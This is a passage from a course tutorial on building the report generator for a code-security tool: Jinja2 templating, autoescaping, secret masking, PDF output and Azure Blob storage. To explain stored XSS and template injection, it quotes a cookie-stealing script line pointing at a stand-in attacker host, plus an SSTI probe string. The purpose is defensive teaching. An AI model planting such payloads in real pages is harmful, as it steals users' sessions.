# Phase 6 · Skill 2: Report Generation (HTML, PDF, JSON)

> **Where this skill is used in CodeGuardian**
> - **Phase 6:** the Report Generator Agent (`services/report_agent/` with `models.py`, `builder.py`, `render.py`, `storage.py`, `templates/`)
> - **Phase 7:** new / existing / fixed tags and the suppressed-findings appendix come from Cosmos DB history and feedback
> - **Phase 8/9:** the `build_report` and `publish` LangGraph nodes; the `report-agent` A2A service (skill `build_report`)
> - **Phase 10:** the PR review comment links to the stored report
> - **Phase 14:** sample HTML, PDF and JSON reports for the seeded repository are submission deliverables
>
> **Prerequisites:** [Phase 6 · Skill 1: Code validation](phase6_skill1_code_validation_and_false_positives.md) (you need `ValidationResult`), [Phase 5 · Skill 3](../phase05_scanner_agent/phase5_skill3_agent_design_and_planning_loops.md) (you need `ScanResult`). Basic HTML and CSS. A storage account and a `reports` container from Phase 1 (`infra/provision.sh`).
>
> **Estimated study time:** 6 to 8 hours, plus 4 hours to build.
>
> **Learning objectives.** By the end you can:
> 1. Turn validated findings into a typed report model with stable `CG-0001` ids, groups and counts computed in code.
> 2. Write Jinja2 templates with inheritance, macros and filters, with autoescaping on, and explain why that prevents XSS from code snippets.
> 3. Implement the project's 9-section report specification.
> 4. Mask secrets consistently in every output format.
> 5. Produce JSON, HTML and PDF from one source of truth, and choose between WeasyPrint and a headless browser.
> 6. Store reports in Azure Blob Storage with Entra ID (or a local connection string) and hand out short-lived SAS links.
> 7. Test the whole thing without Azure.

---

## 1. Why this skill exists

Everything before this phase is invisible to developers. The report is the product: the project document says it "must be readable in five minutes and detailed enough to act on". A report that is wrong (counts that do not add up, a finding pointing at a missing file), unsafe (a secret printed in full, or a code snippet that runs JavaScript in the reader's browser) or unreadable (300 findings in random order) undoes the work of the scanner and validator.

The core design idea is **one source of truth, many views**:

```
 ValidationResult + ScanResult + history                 ┌──► report.json  (canonical, machine-readable)
            │                                             │
            ▼                                             ├──► report.html  (Jinja2, autoescaped)
   build_report()  ──►  Report (Pydantic model)  ─────────┤
   ids, groups, counts,     │                             └──► report.pdf   (HTML → PDF)
   tags, masking (CODE)     ▼
                  Report Validator (Skill 3) checks the model
                            │ approved
                            ▼
                   render + store in Blob Storage ──► SAS link for the PR / API
```

All numbers, ids and groupings are computed **in code** from the findings. The LLM is optional and limited to prose (for example an executive-summary paragraph). Templates only *display* data; they never compute it. That is what makes the report checkable by the Report Validator, which validates the JSON model, and what makes HTML and PDF agree with JSON by construction.

The analogy: an accountant's financial statements. The ledger (JSON) is the truth. The printed annual report (HTML/PDF) is a formatted view of it. Nobody retypes numbers into the annual report by hand, and the auditor (Report Validator) checks the ledger.

---

## 2. Level 1 · Foundations (beginner)

### 2.1 The report specification

The project document (section 7) defines nine sections plus an appendix:

| # | Section | Content | Computed by |
|---|---|---|---|
| 1 | Executive summary | Repo, branch, commit, scan date, tools and model versions, overall risk rating, counts by category and severity, gate result (PR mode) | Code (optional LLM paragraph) |
| 2 | Scope and method | Files scanned and skipped, tools, knowledge sources, limits applied | Code, from `ScanResult` |
| 3 | Findings overview | Table by severity × category, top 5 risky files, new/existing/fixed counts | Code |
| 4 | Detailed findings | Per finding: id, title, category, severity, confidence, file and lines, evidence, explanation, CWE/OWASP, fix with example, source citation | Data from findings |
| 5 | Suppressed findings | Hidden by false-positive/accepted-risk decisions, with who and when | Code, from `ValidationResult.suppressed` |
| 6 | Dependency and secret scan | Vulnerable packages with fixed versions; detected secrets (masked) | Code (filter by rule source) |
| 7 | Code quality | Smells and maintainability metrics | Code |
| 8 | Recommendations | Fix first, fix next, backlog | Code (optional LLM wording) |
| 9 | Validation record | Report Validator result and checks performed | Report Validator (Skill 3) |
| A | Appendix | Raw JSON export, configuration and limitations | Code |

And an example entry: **CG-0007: SQL injection through string-formatted query**, Vulnerability | Critical | Confidence 0.94, `app/db/users.py` lines 42 to 47, the evidence, explanation, CWE-89 / OWASP A03:2021, and a parameterised-query fix.

### 2.2 Stable ids: `CG-0001`

The `finding-schema` skill says ids are assigned by the Report Generator **in a stable order: severity, then path, then line**. Why it matters: developers refer to "CG-0003" in chat and tickets, and evaluation compares reports. If ids depended on the order findings arrived (which varies with concurrency), the same scan would produce different ids.

```python
from common.models import Finding


def assign_ids(findings: list[Finding]) -> list[Finding]:
    ordered = sorted(
        findings, key=lambda f: (-f.severity.rank, f.file_path, f.start_line, f.end_line, f.title)
    )
    return [f.model_copy(update={"id": f"CG-{i:04d}"}) for i, f in enumerate(ordered, start=1)]
```

The extra keys (`end_line`, `title`) make ties deterministic. Note that ids are stable *within* a report, not across scans: across scans, the **fingerprint** is the identity (Phase 7).

### 2.3 Grouping and deduplication

The scanner already merged near-duplicates (Phase 5 · Skill 3). The report generator still deduplicates by **fingerprint** as a safety net, because findings can arrive from several fan-out branches in Phase 8. Then it groups for display:

- by **severity** (the order developers should act in);
- by **category** (vulnerability, bug, error, code_smell);
- by **file** (for "top 5 risky files": count weighted by severity).

```python
from collections import Counter

SEV_WEIGHT = {"critical": 10, "major": 5, "minor": 2, "info": 1}


def top_risky_files(findings, n=5):
    score = Counter()
    for f in findings:
        score[f.file_path] += SEV_WEIGHT[f.severity.value]
    return score.most_common(n)
```

### 2.4 Templating with Jinja2: the basics

Jinja2 turns a template plus data into text. Install it:

```powershell
pip install jinja2
```

```python
from jinja2 import Environment, DictLoader

env = Environment(
    loader=DictLoader(
        {
            "hello.html": "<h1>{{ title }}</h1><ul>{% for f in findings %}<li>{{ f.id }}: {{ f.title }}</li>{% endfor %}</ul>",
        }
    ),
    autoescape=True,
)
print(
    env.get_template("hello.html").render(
        title="Report", findings=[{"id": "CG-0001", "title": "SQL injection"}]
    )
)
```

Output:

```
<h1>Report</h1><ul><li>CG-0001: SQL injection</li></ul>
```

Syntax to know: `{{ expression }}` prints, `{% statement %}` controls (`for`, `if`, `block`, `extends`, `macro`), `{# comment #}`, and `value | filter` transforms (`| upper`, `| length`, `| default("n/a")`).

### 2.5 Autoescaping, and why it matters for code snippets

Your report **displays code from an untrusted repository**. Suppose a scanned file contains:

```python
html = "<script>fetch('https://attacker.example/steal?c=' + document.cookie)</script>"
```

and a finding quotes that line as evidence. Without escaping, the template writes it into the HTML as a real `<script>` element, and it runs in the browser of every developer who opens the report. That is **stored cross-site scripting (XSS)**, injected through your security tool. The attacker only needs to commit a file.

With autoescaping, Jinja2 converts `<`, `>`, `&`, `"` and `'` to HTML entities (`&lt;script&gt;...`), so the browser shows the text instead of running it:

```python
from jinja2 import Environment, DictLoader

tpl = "<pre>{{ evidence }}</pre>"
evil = "<script>alert(1)</script>"
print(Environment(loader=DictLoader({"t": tpl}), autoescape=False).get_template("t").render(evidence=evil))
print(Environment(loader=DictLoader({"t": tpl}), autoescape=True).get_template("t").render(evidence=evil))
```

Output:

```
<pre><script>alert(1)</script></pre>
<pre>&lt;script&gt;alert(1)&lt;/script&gt;</pre>
```

Rules for CodeGuardian templates:

1. `autoescape=True` (or `select_autoescape(...)` that definitely covers your template names).
2. **Never** use `| safe` or `Markup(...)` on anything derived from the repository or from an LLM (titles, explanations and fixes can echo repository text, and an LLM can be induced to produce HTML).
3. Put code in `<pre><code>` elements, escaped.
4. No JavaScript in the report at all, and a restrictive Content-Security-Policy meta tag as defence in depth.

---

## 3. Level 2 · Working knowledge (intermediate)

### 3.1 Environment configuration

```python
from pathlib import Path
from jinja2 import Environment, FileSystemLoader, StrictUndefined, select_autoescape

TEMPLATES = Path(__file__).parent / "templates"

env = Environment(
    loader=FileSystemLoader(TEMPLATES),
    autoescape=select_autoescape(
        enabled_extensions=("html", "htm", "xml"), default_for_string=True, default=True
    ),
    undefined=StrictUndefined,  # a typo in a variable name raises instead of printing ""
    trim_blocks=True,
    lstrip_blocks=True,
)
```

- `select_autoescape` decides by template file extension. With `default=True`, templates with *other* extensions are escaped too, which protects you if someone names a template `report.j2`. For an environment that only produces HTML, `autoescape=True` is the simplest choice.
- `StrictUndefined` turns silent blanks into errors. A report that silently prints nothing where the commit SHA should be is a bug you want to see.
- `trim_blocks`/`lstrip_blocks` keep the output tidy.

### 3.2 Template inheritance

A base template defines the page skeleton with **blocks**; child templates fill them:

```html+jinja
{# templates/base.html #}
<!doctype html>
<html lang="en">
<head>
  <meta charset="utf-8">
  <meta http-equiv="Content-Security-Policy" content="default-src 'none'; style-src 'unsafe-inline'; img-src data:">
  <title>{% block title %}CodeGuardian report{% endblock %}</title>
  <style>{% include "report.css" %}</style>
</head>
<body>
  <header><h1>CodeGuardian AI</h1>{% block subtitle %}{% endblock %}</header>
  <main>{% block content %}{% endblock %}</main>
  <footer>Generated {{ meta.generated_at }} · scan {{ meta.scan_id }}</footer>
</body>
</html>
```

```html+jinja
{# templates/report.html #}
{% extends "base.html" %}
{% block title %}CodeGuardian · {{ meta.repo }}{% endblock %}
{% block content %}
  <section id="summary">...</section>
{% endblock %}
```

CSS is included inline (`{% include "report.css" %}`) so the HTML is a single self-contained file: it renders the same from Blob Storage, from an email attachment, and in the PDF engine, with no external requests. The CSP header forbids scripts and external resources; inline styles are allowed.

### 3.3 Macros: reusable fragments

```html+jinja
{# templates/macros.html #}
{% macro badge(severity) -%}
  <span class="badge sev-{{ severity }}">{{ severity | upper }}</span>
{%- endmacro %}

{% macro finding_card(f) %}
<article class="finding" id="{{ f.id }}">
  <h3>{{ f.id }}: {{ f.title }}</h3>
  <p>{{ badge(f.severity) }} {{ f.category | replace("_", " ") | title }} · confidence {{ "%.2f" | format(f.confidence) }}
     · <span class="tag tag-{{ f.tag }}">{{ f.tag }}</span></p>
  <p class="loc"><code>{{ f.file_path }}</code>, lines {{ f.start_line }} to {{ f.end_line }}</p>
  <pre><code>{{ f.evidence }}</code></pre>
  <p>{{ f.explanation }}</p>
  {% if f.cwe or f.owasp %}<p class="ref">Reference: {{ [f.cwe, f.owasp] | select | join("; ") }}</p>{% endif %}
  <h4>Suggested fix</h4>
  <pre><code>{{ f.suggested_fix }}</code></pre>
  {% if f.rule_id %}<p class="src">Source: {{ f.rule_id }}</p>{% endif %}
</article>
{% endmacro %}
```

Import them in the report template with `{% from "macros.html" import finding_card, badge %}`. Note that macro output is marked safe by Jinja2 (it is template-generated), while every *variable* inside the macro is still escaped.

### 3.4 Custom filters

Filters are Python functions registered on the environment:

```python
from common.logging import mask_secrets


def risk_class(rating: str) -> str:
    return {"critical": "risk-critical", "high": "risk-high", "medium": "risk-medium"}.get(rating, "risk-low")


env.filters["risk_class"] = risk_class
env.filters["mask"] = mask_secrets  # defence in depth; masking is done in the model too
```

Keep filters presentational. Logic that changes meaning (counts, severities, masking policy) belongs in the builder, where it is tested and where the JSON gets it too.

### 3.5 JSON export

The JSON report is simply the Pydantic model:

```python
json_text = report.model_dump_json(indent=2)
```

Because it is the canonical artefact:

- include a `schema_version` field so consumers (evaluation, the PR gate, dashboards) can evolve safely;
- use `mode="json"` dumps (enums as strings, datetimes ISO-8601);
- never put anything in HTML that is not in JSON (the Report Validator checks JSON).

### 3.6 Secret masking in reports

Secrets can reach a report through several paths: Gitleaks evidence, a hard-coded password in an LLM finding's evidence, an LLM explanation quoting the value, or a suggested fix repeating it. Mask **in the builder**, on every text field, before any rendering:

1. The analysis normaliser already masks Gitleaks evidence (first 4 characters, then `****`, per the `finding-schema` skill).
2. The builder applies `mask_secrets` from `common/logging.py` to `evidence`, `explanation`, `suggested_fix` and `title`.
3. For findings whose rule is a secret rule (`gitleaks:*`, or `cwe == "CWE-798"`), the builder also masks any quoted string literal in the evidence longer than 8 characters.

```python
import re
from common.logging import mask_secrets

_QUOTED = re.compile(r"""(['"])([^'"]{4})([^'"]{4,})\1""")


def mask_finding_text(text: str, is_secret: bool) -> str:
    text = mask_secrets(text)
    if is_secret:
        text = _QUOTED.sub(lambda m: f"{m.group(1)}{m.group(2)}****{m.group(1)}", text)
    return text
```

```python
>>> mask_finding_text("API_KEY = 'AKIAFAKEFAKEFAKE1234'", is_secret=True)
"API_KEY = 'AKIA****'"
```

Masking changes evidence text, so the Code Validator's evidence check must already have run (it handles masked evidence, see Skill 1), and the Report Validator's evidence check must also understand `****` (Skill 3).

### 3.7 New, existing and fixed tags

Phase 7 stores findings per repository in Cosmos DB with fingerprints. Given the previous scan's findings:

```
current fingerprints  C        previous fingerprints  P
new      = C − P      shown with tag "new"
existing = C ∩ P      shown with tag "existing"
fixed    = P − C      listed in a "fixed since last scan" table (they are not current findings)
```

In Phase 6 the builder takes `previous: list[Finding] | None`. With `None` (first scan, or memory not built yet), every finding is `new` and the fixed list is empty. Phase 7 supplies the real history.

### 3.8 PDF generation: WeasyPrint vs a headless browser

| | WeasyPrint | Headless Chromium (Playwright) |
|---|---|---|
| How | Python library that lays out HTML/CSS into PDF | Real browser prints the page |
| CSS support | Very good for print CSS (`@page`, page numbers, page breaks) | Full browser CSS; print CSS somewhat weaker |
| JavaScript | None (good: our report has none) | Yes |
| Install on Linux/Docker | `pip install weasyprint` plus Pango system libraries | `pip install playwright` then `playwright install --with-deps chromium` (hundreds of MB) |
| Install on Windows | Needs Pango/GTK libraries, typically via MSYS2; the trickiest part | Works out of the box after `playwright install chromium` |
| Image size impact | Small-medium | Large |
| Security | No script execution | Must disable JS and network for untrusted content |

**Recommendation for CodeGuardian:** WeasyPrint in the container (Linux), because the report is static HTML with print CSS and no scripts. On Windows for local development, either install WeasyPrint's dependencies through MSYS2 (follow the WeasyPrint "First steps / Windows" instructions for your version), run the report agent in Docker, or use Playwright locally behind the same interface.

```python
# WeasyPrint
from weasyprint import HTML

pdf_bytes = HTML(string=html_text, base_url=str(TEMPLATES)).write_pdf()
```

```python
# Playwright (sync API), with JavaScript disabled
from playwright.sync_api import sync_playwright

with sync_playwright() as p:
    browser = p.chromium.launch()
    page = browser.new_context(java_script_enabled=False, offline=True).new_page()
    page.set_content(html_text, wait_until="load")
    pdf_bytes = page.pdf(format="A4", print_background=True)
    browser.close()
```

Docker for WeasyPrint (Phase 12; the package names depend on the Debian release of `python:3.11-slim`, so check the WeasyPrint installation docs):

```dockerfile
RUN apt-get update && apt-get install -y --no-install-recommends \
        libpango-1.0-0 libpangoft2-1.0-0 libharfbuzz-subset0 fonts-dejavu-core \
    && rm -rf /var/lib/apt/lists/*
```

Print CSS worth knowing:

```css
@page { size: A4; margin: 18mm 15mm; @bottom-right { content: "Page " counter(page) " of " counter(pages); } }
.finding { break-inside: avoid; }
pre { white-space: pre-wrap; word-break: break-word; }
h2 { break-after: avoid; }
```

`pre-wrap` matters: long code lines otherwise run off the page in the PDF.

### 3.9 Blob Storage basics

Reports are files, so they go to Blob Storage (`BLOB_ACCOUNT_URL`, container `REPORT_CONTAINER=reports`). The project's `common/azure_clients.py` already builds the client correctly:

```python
def blob_service_client(s: Settings | None = None) -> BlobServiceClient:
    ...
    if s.storage_connection_string:  # local dev only, from your gitignored .env
        return BlobServiceClient.from_connection_string(...)
    return BlobServiceClient(account_url=..., credential=get_credential())  # Entra ID / managed identity
```

Use it everywhere; never construct clients with keys in service code. Uploading:

```python
from azure.storage.blob import ContentSettings
from common.azure_clients import blob_service_client

svc = blob_service_client()
blob = svc.get_blob_client(container="reports", blob="seeded_repo/scan-123/report.json")
blob.upload_blob(
    json_text.encode("utf-8"),
    overwrite=True,
    content_settings=ContentSettings(content_type="application/json; charset=utf-8"),
)
```

With Entra ID, the identity needs the **Storage Blob Data Contributor** role on the account or container (Phase 1 assigned it to the managed identity; assign it to your own user for local work). Without it you get `AuthorizationPermissionMismatch` (403).

Naming convention: `<repo>/<scan_id>/report.{json,html,pdf}`. One folder per scan makes listing, retention rules and deletion easy.

### 3.10 SAS links

Blob containers stay **private**. To give a developer (or a PR comment) a link, generate a **Shared Access Signature (SAS)**: a signed URL granting limited access (read only, one blob, short expiry).

- With Entra ID, use a **user delegation SAS**: signed with a key obtained from Entra ID. No account key is involved, and it is the recommended kind. The identity needs permission to get a user delegation key (included in Storage Blob Data Contributor).
- With a connection string (local only), you can sign with the account key (a *service SAS*).

```python
from datetime import datetime, timedelta, timezone
from azure.storage.blob import BlobSasPermissions, generate_blob_sas


def read_link(svc, container: str, name: str, hours: int = 24) -> str:
    start = datetime.now(timezone.utc) - timedelta(minutes=5)  # clock-skew allowance
    expiry = start + timedelta(hours=hours)
    if svc.credential is not None and hasattr(svc.credential, "account_key"):  # connection-string client
        sas = generate_blob_sas(
            svc.account_name,
            container,
            name,
            account_key=svc.credential.account_key,
            permission=BlobSasPermissions(read=True),
            expiry=expiry,
            start=start,
        )
    else:  # Entra ID client
        key = svc.get_user_delegation_key(key_start_time=start, key_expiry_time=expiry)
        sas = generate_blob_sas(
            svc.account_name,
            container,
            name,
            user_delegation_key=key,
            permission=BlobSasPermissions(read=True),
            expiry=expiry,
            start=start,
        )
    return f"{svc.url.rstrip('/')}/{container}/{name}?{sas}"
```

> **(version-sensitive)** Check how your `azure-storage-blob` version exposes the account key on a connection-string client (`svc.credential.account_key` in current versions). User delegation keys are valid for at most 7 days.

A SAS URL is a bearer credential: anyone holding it can read the report until expiry. Keep expiry short, do not log full SAS URLs, and for PR comments prefer a link to the orchestrator's authenticated `GET /scans/{id}` endpoint if you build one.

---

## 4. Level 3 · Production depth (advanced)

### 4.1 Security of the report itself

| Threat | Control |
|---|---|
| XSS from evidence, titles or LLM text | Autoescape, no `| safe`, no JS, CSP meta tag, `<pre><code>` |
| HTML served from Blob running in the storage domain | No scripts in the report; optionally serve with `Content-Disposition: attachment`, or serve through the orchestrator |
| Secrets in reports | Normaliser masking + builder masking on all text fields + log masking; Report Validator checks for unmasked secret patterns (Skill 3) |
| Leaked SAS links | Short expiry, read-only, single blob, user delegation SAS, no logging of URLs |
| PDF engine fetching remote resources | Self-contained HTML; WeasyPrint `url_fetcher` that refuses network URLs; Playwright `offline=True` |
| Template injection (SSTI) | Templates come only from the repo's `templates/` folder; never build a template from data (`env.from_string(user_text)` is forbidden) |

The last one deserves emphasis. **Server-side template injection** happens when *data* is used as a *template*. Jinja2 expressions can reach Python internals; a repository string like `{{ ''.__class__.__mro__ }}` rendered as a template is a code-execution risk. Data is always passed as variables, which are never evaluated.

For strong isolation, Jinja2 also offers `jinja2.sandbox.SandboxedEnvironment`, which restricts attribute access. It is not needed when templates are trusted files, but it is cheap insurance.

### 4.2 Determinism and testability

The same inputs must produce byte-identical JSON (except `generated_at`). That needs: stable sorting everywhere (ids, groups, top files, recommendations), no dict-ordering surprises, and timestamps injected as parameters. Then **snapshot tests** become possible: render a fixed input and compare with a checked-in expected file.

### 4.3 Performance and size

- A report with hundreds of findings is fine as HTML; PDF rendering time grows with page count (WeasyPrint can take seconds for 100+ pages). Render PDFs off the critical path in PR mode (the gate decision does not wait for the PDF).
- Cap evidence size per finding (for example 20 lines) in the builder; long evidence makes reports unreadable.
- Upload with `overwrite=True` and set `content_type` so browsers display rather than download (or the opposite, deliberately).

### 4.4 Failure handling

- **JSON build fails:** a bug; the orchestrator fails the run (PR mode: block).
- **Report Validator rejects:** rebuild up to `MAX_REPORT_REBUILDS=2` (Skill 3), then fail closed.
- **HTML render fails:** treat like JSON failure (a template bug).
- **PDF render fails:** in full-scan mode, store JSON and HTML, record "PDF unavailable: <reason>" in the report metadata and logs, and surface it. In PR mode the gate decides from JSON, so a PDF failure does not change the decision, but it must be visible.
- **Blob upload fails:** retry (the SDK retries transient errors), then fail the `publish` step. Never report a link that does not exist.

### 4.5 Observability and cost

Log report size, counts, render durations per format and upload duration with `scan_id`. Reports are small; storage cost is negligible, but set a lifecycle management rule on the container (for example, move to cool tier after 30 days, delete after 180) so old reports with code snippets do not accumulate forever.

---

## 5. Level 4 · Applying it in CodeGuardian: build the Report Generator

All files are **you will build this**.

### 5.1 Layout

```
services/report_agent/
    __init__.py
    models.py        # Report, ReportFinding, Summary, ...
    builder.py       # build_report(): ids, groups, counts, tags, masking (pure)
    render.py        # render_html(), render_pdf()
    storage.py       # store_report() using common.azure_clients.blob_service_client
    agent.py         # entry points used by the orchestrator / A2A
    templates/
        base.html
        report.html
        macros.html
        report.css
tests/
    test_report_builder.py
    test_report_render.py
```

### 5.2 The report model

```python
# services/report_agent/models.py
from __future__ import annotations

from datetime import datetime
from typing import Literal

from pydantic import BaseModel, Field

from common.models import Finding

SCHEMA_VERSION = "1.0"
Tag = Literal["new", "existing"]


class ReportFinding(Finding):
    """A Finding as it appears in a report: final CG id, change tag."""

    tag: Tag = "new"


class FixedFinding(BaseModel):
    fingerprint: str
    title: str
    file_path: str
    rule_id: str | None = None


class SuppressedEntry(BaseModel):
    finding: Finding
    decision: str
    decided_by: str
    decided_at: str
    reason: str = ""


class Meta(BaseModel):
    schema_version: str = SCHEMA_VERSION
    scan_id: str
    repo: str
    branch: str | None = None
    commit: str | None = None
    mode: Literal["full", "pr"] = "full"
    generated_at: datetime
    tools: dict[str, str] = Field(default_factory=dict)  # {"bandit": "1.8.x", "semgrep": "...", ...}
    model_deployment: str
    prompt_versions: dict[str, str] = Field(default_factory=dict)
    knowledge_sources: list[str] = Field(default_factory=list)
    gate_result: str | None = None  # filled in PR mode by the PR gate
    pdf_status: str = "pending"


class Scope(BaseModel):
    files_total: int
    files_llm_analysed: list[str]
    files_skipped: list[dict]
    tool_errors: dict[str, str]
    limits: dict[str, int]
    complete: bool


class Summary(BaseModel):
    total: int
    by_severity: dict[str, int]
    by_category: dict[str, int]
    by_severity_category: dict[str, dict[str, int]]
    new: int
    existing: int
    fixed: int
    suppressed: int
    risk_rating: Literal["critical", "high", "medium", "low", "none"]
    top_files: list[tuple[str, int]]


class Recommendations(BaseModel):
    fix_first: list[str]  # finding ids
    fix_next: list[str]
    backlog: list[str]


class ValidationRecord(BaseModel):
    status: Literal["not_run", "approved", "defects"] = "not_run"
    checks: list[str] = Field(default_factory=list)
    defects: list[dict] = Field(default_factory=list)
    attempts: int = 0


class Report(BaseModel):
    meta: Meta
    executive_summary: str
    scope: Scope
    summary: Summary
    findings: list[ReportFinding]
    suppressed: list[SuppressedEntry]
    dependencies: list[str]  # ids of dependency findings (section 6)
    secrets: list[str]  # ids of secret findings (section 6)
    code_quality: list[str]  # ids of code smells (section 7)
    fixed_since_last_scan: list[FixedFinding]
    recommendations: Recommendations
    validation: ValidationRecord = Field(default_factory=ValidationRecord)
    limitations: list[str] = Field(default_factory=list)
```

Sections 6 and 7 refer to findings **by id** instead of copying them, so there is exactly one copy of each finding and the counts cannot diverge.

### 5.3 The builder

```python
# services/report_agent/builder.py
from __future__ import annotations

import re
from collections import Counter
from datetime import datetime

from common.logging import mask_secrets
from common.models import Category, Finding, Severity
from services.report_agent.models import (
    FixedFinding,
    Meta,
    Recommendations,
    Report,
    ReportFinding,
    Scope,
    SuppressedEntry,
    Summary,
)

SEV_WEIGHT = {"critical": 10, "major": 5, "minor": 2, "info": 1}
MAX_EVIDENCE_LINES = 20
_QUOTED = re.compile(r"""(['"])([^'"]{4})([^'"]{4,})\1""")


def is_secret(f: Finding) -> bool:
    return (f.rule_id or "").startswith("gitleaks:") or f.cwe == "CWE-798"


def is_dependency(f: Finding) -> bool:
    return (f.rule_id or "").startswith("pip-audit:")


def mask_text(text: str, secret: bool) -> str:
    text = mask_secrets(text)
    return _QUOTED.sub(lambda m: f"{m.group(1)}{m.group(2)}****{m.group(1)}", text) if secret else text


def _sanitise(f: Finding) -> Finding:
    secret = is_secret(f)
    lines = f.evidence.splitlines()
    evidence = "\n".join(lines[:MAX_EVIDENCE_LINES]) + ("\n..." if len(lines) > MAX_EVIDENCE_LINES else "")
    return f.model_copy(
        update={
            "title": mask_text(f.title, secret),
            "evidence": mask_text(evidence, secret),
            "explanation": mask_text(f.explanation, secret),
            "suggested_fix": mask_text(f.suggested_fix, secret),
        }
    )


def dedupe(findings: list[Finding]) -> list[Finding]:
    best: dict[str, Finding] = {}
    for f in findings:
        cur = best.get(f.fingerprint)
        if cur is None or (f.severity.rank, f.confidence) > (cur.severity.rank, cur.confidence):
            best[f.fingerprint] = f
    return list(best.values())


def assign_ids(findings: list[Finding]) -> list[Finding]:
    ordered = sorted(
        findings, key=lambda f: (-f.severity.rank, f.file_path, f.start_line, f.end_line, f.title)
    )
    return [f.model_copy(update={"id": f"CG-{i:04d}"}) for i, f in enumerate(ordered, start=1)]


def risk_rating(findings: list[Finding]) -> str:
    sev = {f.severity for f in findings if f.category != Category.CODE_SMELL}
    if Severity.CRITICAL in sev:
        return "critical"
    if Severity.MAJOR in sev:
        return "high"
    if Severity.MINOR in sev:
        return "medium"
    return "low" if findings else "none"


def build_summary(findings: list[ReportFinding], fixed: int, suppressed: int) -> Summary:
    by_sev = {s.value: 0 for s in Severity}
    by_cat = {c.value: 0 for c in Category}
    matrix = {s.value: {c.value: 0 for c in Category} for s in Severity}
    for f in findings:
        by_sev[f.severity.value] += 1
        by_cat[f.category.value] += 1
        matrix[f.severity.value][f.category.value] += 1
    score = Counter()
    for f in findings:
        score[f.file_path] += SEV_WEIGHT[f.severity.value]
    top = sorted(score.items(), key=lambda kv: (-kv[1], kv[0]))[:5]
    return Summary(
        total=len(findings),
        by_severity=by_sev,
        by_category=by_cat,
        by_severity_category=matrix,
        new=sum(f.tag == "new" for f in findings),
        existing=sum(f.tag == "existing" for f in findings),
        fixed=fixed,
        suppressed=suppressed,
        risk_rating=risk_rating(findings),
        top_files=top,
    )


def recommendations(findings: list[ReportFinding]) -> Recommendations:
    first, nxt, backlog = [], [], []
    for f in findings:  # already in id order
        blocking = f.severity in (Severity.CRITICAL, Severity.MAJOR) and f.category != Category.CODE_SMELL
        if blocking:
            first.append(f.id)
        elif f.severity == Severity.MINOR and f.category != Category.CODE_SMELL:
            nxt.append(f.id)
        else:
            backlog.append(f.id)
    return Recommendations(fix_first=first, fix_next=nxt, backlog=backlog)


def executive_summary(meta: Meta, s: Summary) -> str:
    return (
        f"CodeGuardian scanned {meta.repo}"
        f"{' at ' + meta.commit[:12] if meta.commit else ''} and reports {s.total} findings "
        f"({s.by_severity['critical']} critical, {s.by_severity['major']} major, "
        f"{s.by_severity['minor']} minor, {s.by_severity['info']} info). Overall risk: {s.risk_rating}."
    )


def build_report(
    *,
    validated: list[Finding],
    suppressed: list,
    scan,
    meta: Meta,
    previous: list[Finding] | None = None,
    limits: dict[str, int] | None = None,
) -> Report:
    """Pure function: same inputs -> same report (meta.generated_at is supplied by the caller)."""
    current = assign_ids([_sanitise(f) for f in dedupe(validated)])
    prev_fps = {f.fingerprint for f in previous or []}
    # Fingerprints are computed from evidence; compute them on the ORIGINAL findings, before masking.
    orig_fp = {(f.file_path, f.start_line, f.title): f.fingerprint for f in validated}
    rfs: list[ReportFinding] = []
    cur_fps: set[str] = set()
    for f in current:
        fp = orig_fp.get((f.file_path, f.start_line, f.title), f.fingerprint)
        cur_fps.add(fp)
        rfs.append(ReportFinding(**f.model_dump(), tag="existing" if fp in prev_fps else "new"))
    fixed = sorted(
        (
            FixedFinding(fingerprint=p.fingerprint, title=p.title, file_path=p.file_path, rule_id=p.rule_id)
            for p in previous or []
            if p.fingerprint not in cur_fps
        ),
        key=lambda x: (x.file_path, x.title),
    )
    sup = [
        SuppressedEntry(
            finding=_sanitise(s.finding),
            decision=s.decision,
            decided_by=s.decided_by,
            decided_at=s.decided_at,
            reason=s.reason,
        )
        for s in suppressed
    ]
    summary = build_summary(rfs, fixed=len(fixed), suppressed=len(sup))
    scope = Scope(
        files_total=scan.files_total,
        files_llm_analysed=list(scan.files_llm_analysed),
        files_skipped=[x.model_dump() for x in scan.files_skipped],
        tool_errors=dict(scan.tool_errors),
        limits=limits or {},
        complete=scan.complete,
    )
    limitations = []
    if not scan.complete:
        limitations.append("Scan incomplete: see skipped files and tool errors in Scope and method.")
    return Report(
        meta=meta,
        executive_summary=executive_summary(meta, summary),
        scope=scope,
        summary=summary,
        findings=rfs,
        suppressed=sup,
        dependencies=[f.id for f in rfs if is_dependency(f)],
        secrets=[f.id for f in rfs if is_secret(f)],
        code_quality=[f.id for f in rfs if f.category == Category.CODE_SMELL],
        fixed_since_last_scan=fixed,
        recommendations=recommendations(rfs),
        limitations=limitations,
    )
```

Notes:

- The `(file_path, start_line, title)` lookup for the original fingerprint is there because masking changes the evidence, and the fingerprint hashes the evidence. A cleaner alternative, if you own `common/models.py`, is an optional `fingerprint_hint: str | None = None` field set before masking. Adding an optional field with a default is allowed by the `finding-schema` rules.
- The executive summary is deterministic. If you want an LLM-written paragraph, generate it from the `Summary` numbers only, label it, and let the Report Validator's judgement check review it (Skill 3). Numbers in prose must come from code.
- `scan` is the Phase 5 `ScanResult`; `suppressed` is `ValidationResult.suppressed` from Skill 1.

### 5.4 Templates

`templates/report.html` (abridged but complete in structure; expand the styling as you like):

```html+jinja
{% extends "base.html" %}
{% from "macros.html" import finding_card, badge %}
{% block title %}CodeGuardian · {{ r.meta.repo }}{% endblock %}
{% block subtitle %}<p>{{ r.meta.repo }}{% if r.meta.branch %} · {{ r.meta.branch }}{% endif %}
  {% if r.meta.commit %} · <code>{{ r.meta.commit[:12] }}</code>{% endif %}</p>{% endblock %}
{% block content %}

<section id="s1"><h2>1. Executive summary</h2>
  <p class="{{ r.summary.risk_rating | risk_class }}">Overall risk: <strong>{{ r.summary.risk_rating | upper }}</strong>
  {% if r.meta.gate_result %} · Gate result: <strong>{{ r.meta.gate_result }}</strong>{% endif %}</p>
  <p>{{ r.executive_summary }}</p>
  <p>Scan date {{ r.meta.generated_at.strftime("%Y-%m-%d %H:%M UTC") }} · model deployment {{ r.meta.model_deployment }}
     · tools: {% for t, v in r.meta.tools | dictsort %}{{ t }} {{ v }}{% if not loop.last %}, {% endif %}{% endfor %}</p>
</section>

<section id="s2"><h2>2. Scope and method</h2>
  <p>{{ r.scope.files_total }} files in repository; {{ r.scope.files_llm_analysed | length }} analysed by the LLM;
